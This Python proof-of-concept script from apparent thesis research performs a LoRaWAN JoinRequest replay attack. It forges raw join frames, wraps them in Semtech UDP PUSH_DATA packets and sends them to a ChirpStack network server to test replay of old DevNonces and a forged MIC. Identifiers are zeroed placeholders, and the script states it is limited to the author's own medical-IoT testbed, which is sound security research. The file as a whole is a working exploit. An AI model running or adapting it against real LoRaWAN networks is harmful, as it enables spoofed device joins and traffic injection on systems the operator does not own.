#!/usr/bin/env python3
"""
LoRaWAN Join Request Replay Attack — Proof of Concept
======================================================
Part of: Cross-Layer Threat Modeling of a BLE + LoRaWAN Medical IoT Wearable
Target : Own testbed (RAK4630 + SenseCAP M2 + ChirpStack)

ETHICAL NOTE: This script targets only the researcher's own testbed.
Never use against systems you do not own or have explicit permission to test.

>>> BEFORE RUNNING: fill in the CONFIGURATION block with YOUR OWN testbed
    values. Never commit real keys or identifiers to a public repo.
"""

import socket
import struct
import json
import base64
import random
import time

# ============================================================
# CONFIGURATION  — fill in with YOUR OWN testbed values
# ============================================================
CHIRPSTACK_HOST = "YOUR_SERVER_IP"   # network server / gateway IP (e.g. 127.0.0.1)
CHIRPSTACK_UDP  = 1700               # Semtech UDP Packet Forwarder port

# Gateway EUI — REPLACE with your gateway's EUI
GATEWAY_EUI = bytes.fromhex("0000000000000000")

# JoinRequest identifiers — REPLACE with your device's values
JOIN_EUI     = bytes.fromhex("0000000000000000")
DEV_EUI      = bytes.fromhex("0000000000000000")
MIC_ORIGINAL = bytes([0x00, 0x00, 0x00, 0x00])   # REPLACE: MIC from your captured JoinRequest

# Example DevNonce values captured across successive join attempts
# (replace with your own captures; these illustrate the non-monotonic pattern)
CAPTURED_NONCES = [0, 0, 0]

# RF parameters (from captured log)
FREQUENCY = 868.3        # MHz
SF_BW     = "SF7BW125"
RSSI      = -106         # dBm
SNR       = 10.2         # dB

# ============================================================
# FRAME BUILDERS
# ============================================================

def build_join_request_bytes(join_eui, dev_eui, dev_nonce, mic):
    """
    Reconstruct a raw LoRaWAN JoinRequest PHY frame (23 bytes).
    Format: MHDR(1) | JoinEUI(8,LE) | DevEUI(8,LE) | DevNonce(2,LE) | MIC(4)
    """
    mhdr         = bytes([0x00])                 # MType = JoinRequest
    join_eui_le  = join_eui[::-1]               # LoRaWAN: little-endian
    dev_eui_le   = dev_eui[::-1]                # LoRaWAN: little-endian
    nonce_bytes  = struct.pack("<H", dev_nonce)  # 2-byte little-endian
    return mhdr + join_eui_le + dev_eui_le + nonce_bytes + mic


def build_udp_push_data(gateway_eui, phy_bytes, freq, datr, rssi, snr):
    """
    Wrap the PHY frame in a Semtech UDP Packet Forwarder PUSH_DATA packet.
    The gateway uses this protocol to forward received LoRa frames to the
    ChirpStack network server.
    """
    data_b64 = base64.b64encode(phy_bytes).decode()

    rxpk_json = json.dumps({
        "rxpk": [{
            "time": time.strftime("%Y-%m-%dT%H:%M:%S.000000Z", time.gmtime()),
            "tmst": random.randint(1_000_000, 4_000_000_000),
            "freq": freq,
            "chan": 1,
            "rfch": 1,
            "stat": 1,
            "modu": "LORA",
            "datr": datr,
            "codr": "4/5",
            "lsnr": snr,
            "rssi": rssi,
            "size": len(phy_bytes),
            "data": data_b64
        }]
    }).encode()

    # Semtech UDP header: version(1) + random token(2) + PUSH_DATA(1) + GW MAC(8)
    header = (
        bytes([0x02])       +   # protocol version
        random.randbytes(2) +   # random token
        bytes([0x00])       +   # PUSH_DATA identifier
        gateway_eui             # 8-byte gateway EUI
    )
    return header + rxpk_json


# ============================================================
# SEND & OBSERVE
# ============================================================

def send_and_observe(label, dev_nonce, mic, pre_delay=0):
    """
    Build a JoinRequest frame, send it as a UDP PUSH_DATA to ChirpStack,
    and wait for a PUSH_ACK response.
    """
    if pre_delay:
        print(f"\n  [*] Waiting {pre_delay}s before sending...")
        time.sleep(pre_delay)

    frame  = build_join_request_bytes(JOIN_EUI, DEV_EUI, dev_nonce, mic)
    packet = build_udp_push_data(
        GATEWAY_EUI, frame, FREQUENCY, SF_BW, RSSI, SNR
    )

    print(f"\n{'-' * 60}")
    print(f"  [EXPERIMENT] {label}")
    print(f"  DevNonce  : {dev_nonce} (0x{dev_nonce:04X})")
    print(f"  PHY frame : {frame.hex()}  ({len(frame)} bytes)")

    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(3)
        s.sendto(packet, (CHIRPSTACK_HOST, CHIRPSTACK_UDP))
        print(f"  Sent UDP  -> {CHIRPSTACK_HOST}:{CHIRPSTACK_UDP}")

        try:
            resp, _ = s.recvfrom(64)
            if len(resp) >= 4 and resp[3] == 0x01:   # PUSH_ACK
                print("  PUSH_ACK  -> Gateway layer accepted the packet")
                print("  NOTE: Check ChirpStack frames for server-level decision.")
            else:
                print(f"  Response  -> {resp.hex()}")
        except socket.timeout:
            print("  TIMEOUT   -> No PUSH_ACK received.")
            print("  REASON    -> UDP port 1700 may only accept localhost traffic.")
            print("  ACTION    -> Check ChirpStack LoRaWAN frames anyway;")
            print("               if a frame appears, it may have reached the server.")

    print(f"  -> NOW check: ChirpStack -> Device -> LoRaWAN frames")


# ============================================================
# MAIN ATTACK SEQUENCE
# ============================================================

def run_replay_attack():
    print("=" * 60)
    print("  LoRaWAN Join Request Replay Attack — PoC")
    print("  Thesis security research | Authorized testbed only")
    print("=" * 60)
    print()
    print("  Testbed :")
    print(f"    End device  : RAK4630  (DevEUI {DEV_EUI.hex()})")
    print(f"    Gateway     : SenseCAP M2  (EUI {GATEWAY_EUI.hex()})")
    print(f"    Network srv : ChirpStack @ {CHIRPSTACK_HOST}:{CHIRPSTACK_UDP}")
    print(f"    Region      : EU868 | LoRaWAN 1.0.3 | {FREQUENCY} MHz SF7")
    print()
    print("  Captured DevNonce values (non-monotonic -> random -> 1.0.x):")
    for i, n in enumerate(CAPTURED_NONCES, 1):
        print(f"    Attempt {i}: {n}")

    # -- Experiment 1: Exact replay of most recent JoinRequest
    send_and_observe(
        "Exact replay — same DevNonce + original MIC",
        dev_nonce=CAPTURED_NONCES[-1],
        mic=MIC_ORIGINAL
    )

    # -- Experiment 2: Replay of an older captured DevNonce
    send_and_observe(
        "Older nonce replay — older DevNonce + original MIC",
        dev_nonce=CAPTURED_NONCES[0],
        mic=MIC_ORIGINAL,
        pre_delay=3
    )

    # -- Experiment 3: Random DevNonce + forged MIC (MIC integrity check)
    forged_mic = bytes([0xAA, 0xBB, 0xCC, 0xDD])
    send_and_observe(
        "Forged MIC — random DevNonce + invalid MIC (baseline: MIC matters)",
        dev_nonce=random.randint(1, 65535),
        mic=forged_mic,
        pre_delay=3
    )

    print()
    print("=" * 60)
    print("  All three experiments completed.")
    print()
    print("  Expected results (LoRaWAN 1.0.3 behaviour):")
    print("    Exp 1 — Rejected: DevNonce recently seen by server.")
    print("    Exp 2 — Rejected or ACCEPTED if nonce aged out of window.")
    print("            --> If ACCEPTED: replay attack confirmed! (paper result)")
    print("    Exp 3 — Rejected: MIC verification failure (server intact).")
    print()
    print("  Document each outcome in the Proof-of-Concept section.")
    print("=" * 60)


if __name__ == "__main__":
    run_replay_attack()
